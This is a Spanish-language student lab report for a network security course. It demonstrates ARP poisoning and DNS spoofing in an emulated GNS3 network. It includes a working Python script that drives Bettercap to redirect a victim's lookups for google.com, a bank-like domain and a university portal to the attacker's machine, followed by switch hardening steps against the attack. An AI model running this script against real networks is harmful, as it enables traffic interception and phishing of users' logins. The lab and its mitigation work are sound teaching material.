# 🛡️ Security Audit: DNS Spoofing & Man-in-the-Middle (MitM)

### 📝 Información del Estudiante

* **Institución:** Instituto Tecnológico de Las Américas (ITLA)
* **Asignatura:** Seguridad de Redes
* **Auditor Técnico:** Zoe Daniela Bobonagua Acevedo
* **Matrícula:** 2025-0839
* **Evidencia Audiovisual:**  [▶️ Ver Video de Demostración](https://youtu.be/27cNNTZyf2w)

---

### 🎯 1. Objetivo del Laboratorio

El propósito fundamental de esta auditoría es evaluar la seguridad de los mecanismos de resolución de nombres y enrutamiento en redes de área local frente a la ausencia de autenticación nativa en los protocolos ARP y DNS.

La práctica demuestra cómo un nodo no autorizado (`kali-1`) puede ejecutar un envenenamiento de tablas ARP para interceptar el tráfico de una víctima y, posteriormente, inyectar respuestas DNS falsificadas utilizando **Bettercap**, redirigiendo las solicitudes de dominios específicos hacia un servidor controlado por el auditor.

---

### 📐 2. Arquitectura de la Red Emulada

La infraestructura física y lógica fue replicada en GNS3 operando bajo el segmento IP de gestión/auditoría `20.25.83.0/24`.

#### Diagrama de Flujo Lógico

```
                      +-----------------------+
                      |       Gateway         |
                      |   (Router/DNS Real)   |
                      |      20.25.83.1       |
                      +-----------------------+
                                  |
                                  | 
                      +-----------------------+
                      |       Sw-Access       |
                      |    (Cisco IOSv-L2)    |
                      +-----------------------+
                         | Gi1/2           | Gi1/1
                         |                 |
                         | e0              | e0
          +--------------------+     +--------------------+
          |    kali-1 (VM)     |     |     PC1 (VPCS)     |
          |  Auditor (Atacante)|     |   Cliente de Red   |
          |    20.25.83.99     |     |    20.25.83.11     |
          +--------------------+     +--------------------+

```

#### Cuadro de Direccionamiento e Interfaces

| Dispositivo | Interfaz Física | Dirección IP | Máscara de Red | Rol Operativo en la Red |
| --- | --- | --- | --- | --- |
| **Gateway** | Gi0/0 | `20.25.83.1` | `255.255.255.0` | Puerta de enlace y Servidor DNS legítimo |
| **Sw-Access** | Gi0/0 | Gestión Local | N/A | Conmutador de distribución de Capa 2 |
| **kali-1** | eth0 | `20.25.83.99` | `255.255.255.0` | Estación de Auditoría (Instancia de Bettercap) |
| **PC1** | e0 | `20.25.83.11` | `255.255.255.0` | Estación de trabajo del usuario (Nodo Víctima) |

---

### 💻 3. Documentación Técnica de la Automatización (`dns_attack.py`)

#### Análisis Operativo del Código

El script en Python automatiza el despliegue del entorno interactivo de Bettercap mediante la creación y ejecución dinámica de un archivo de comandos personalizados (*Caplet*). Su lógica operativa consta de:

1. **Validación de Privilegios:** Comprueba que el script se ejecute con UID 0 (`root`/`sudo`), mandatorio para alterar sockets de red y poner la interfaz en modo promiscuo.
2. **Generación del Caplet (`dns_attack.cap`):** Define de forma automatizada las directrices que Bettercap interpretará.
3. **Mapeo de Parámetros:**
* `arp.spoof.targets`: Define el objetivo específico a interceptar (`PC1`).
* `dns.spoof.domains`: Establece los nombres de dominio que se suplantarán (ej. *google.com*, *aula.uapa.edu.do*).
* `dns.spoof.address`: Apunta el registro "A" falsificado hacia la IP del servidor de auditoría (`kali-1`).



#### Código de la Herramienta

```python
#!/usr/bin/env python3
import os
import sys
import subprocess
import time

INTERFACE = "eth0"
TARGET_IP = "20.25.83.11"
FAKE_IP = "20.25.83.99"
DOMAINS = "google.com,mi-banco.com,aula.uapa.edu.do"
CAPLET_FILE = "dns_attack.cap"

def verificar_privilegios():
    """Asegura que el script se ejecute con permisos de root"""
    if os.getuid() != 0:
        print("[-] Error: Este script requiere privilegios de administrador.")
        print(f"[*] Intenta ejecutarlo usando: sudo python3 {sys.argv[0]}")
        sys.exit(1)

def crear_archivo_caplet():
    """Genera las instrucciones dinámicas para los módulos de Bettercap"""
    print("[*] Generando archivo caplet de configuración...")
    contenido_caplet = f"""# Configuración de automatización MitM + DNS Spoofing
set arp.spoof.targets {TARGET_IP}
set dns.spoof.domains {DOMAINS}
set dns.spoof.address {FAKE_IP}

# Inicialización de módulos
arp.spoof on
dns.spoof on
net.sniff on
"""
    with open(CAPLET_FILE, "w") as f:
        f.write(contenido_caplet)
    print(f"[+] Archivo {CAPLET_FILE} creado correctamente.")

def ejecutar_ataque_bettercap():
    verificar_privilegios()
    crear_archivo_caplet()
    
    print(f"[*] Iniciando automatización de ataque de DNS Spoofing en la interfaz {INTERFACE}...")
    
    # Construcción del comando nativo para invocar Bettercap junto al caplet
    comando = ["bettercap", "-iface", INTERFACE, "-caplet", CAPLET_FILE]
    
    try:
        print("[+] Activando envenenamiento ARP e inyección de respuestas DNS...")
        print("[*] El ataque permanecerá activo. Presione CTRL+C en cualquier momento para detenerlo.")
        
        # Se ejecuta el proceso manteniendo la salida en consola para monitorear las queries de la víctima
        subprocess.run(comando, check=True)
        
    except FileNotFoundError:
        print("[-] Error: 'bettercap' no se encuentra instalado en este sistema.")
        print("[*] Puedes instalarlo ejecutando: sudo apt update && sudo apt install bettercap -y")
    except KeyboardInterrupt:
        print("\n[-] Ataque detenido por el usuario. Limpiando entorno...")
    finally:
        if os.path.exists(CAPLET_FILE):
            os.remove(CAPLET_FILE)
            print("[+] Archivo temporal caplet removido.")

if __name__ == "__main__":
    ejecutar_ataque_bettercap()

```

---

### 🚀 4. Guía de Ejecución y Diagnóstico de Anomalías

#### Paso 1: Comprobar el Estado Original (Línea Base Segura)

Antes de iniciar la inyección, valide desde la máquina víctima (`PC1`) que la resolución de nombres apunta hacia servidores e IPs legítimas y que la dirección física (MAC) del gateway coincide con la real:

```bash
PC1> ping google.com
# Resolviendo de forma correcta a una IP pública e internet real.

PC1> show arp
# Muestra la dirección MAC legítima acoplada a la IP del Gateway 20.25.83.1

```

#### Paso 2: Ejecución del Script de Auditoría DNS

Ejecute la automatización en la máquina `kali-1` para iniciar la alteración del tráfico:

```bash
chmod +x dns_attack.py
sudo ./dns_attack.py

```

#### Paso 3: Evidencia de la Suplantación de Identidad

Vuelva a la consola de la víctima (`PC1`) e intente consultar uno de los dominios auditados:

```bash
PC1> ping google.com
# El tráfico ya no viaja al exterior. Ahora responde de forma local desde la IP:
84 bytes from 20.25.83.99 icmp_seq=1 ttl=64 time=0.421 ms

```

En la consola de Bettercap en `kali-1`, se observarán líneas detalladas alertando la captura del query:

```text
[dns.spoof] spoofing request for 'google.com' to '20.25.83.99'

```

---

### 🛠️ 5. Plan de Mitigación e Ingeniería de Hardening

> [!IMPORTANT]
> Para bloquear de forma definitiva los ataques de DNS Spoofing en entornos conmutados locales, se debe mitigar el vector raíz: la interceptación ARP, así como robustecer la validación del protocolo de nombres.

#### Configuración Defensiva (Copiar y pegar en Sw-Access)

Para inmunizar el conmutador **Sw-Access** contra la suplantación de identidad mediante inspección dinámica de tablas ARP (DAI), aplique las siguientes directivas globales y de interfaz:

```ios
configure terminal
!
! 1. Habilitar la validación y mapeo de DHCP Snooping para construir la base de datos confiable
ip dhcp snooping
ip dhcp snooping vlan 83
!
! 2. Activar Dynamic ARP Inspection (DAI) para interceptar tramas ARP falsas
ip arp inspection vlan 83
!
! 3. Configurar el puerto del Gateway/Router legítimo como puerto de CONFIANZA
interface gigabitEthernet 0/0
 ip dhcp snooping trust
 ip arp inspection trust
exit
end

```

#### Comprobación de la Eficiencia de la Defensa

Si se intenta arrancar el script de Bettercap desde `kali-1` tras aplicar este endurecimiento de configuración, el switch **Sw-Access** detectará de inmediato que las tramas ARP enviadas por la interfaz `Gi1/2` no coinciden con la base de datos de enlaces autorizados y las descartará.

La víctima mantendrá su comunicación directa con el router, el módulo `dns.spoof` nunca llegará a escuchar las peticiones de `PC1`, imposibilitando la ejecución del ataque de forma absoluta.

---

### ⚖️ 6. Aviso de Uso Académico

Este proyecto ha sido desarrollado exclusivamente bajo un entorno académico controlado dentro de los laboratorios del ITLA para la materia Seguridad de Redes. Queda estrictamente prohibido el uso de estas técnicas en redes de producción o infraestructuras externas sin los debidos permisos explícitos de los administradores de sistemas.
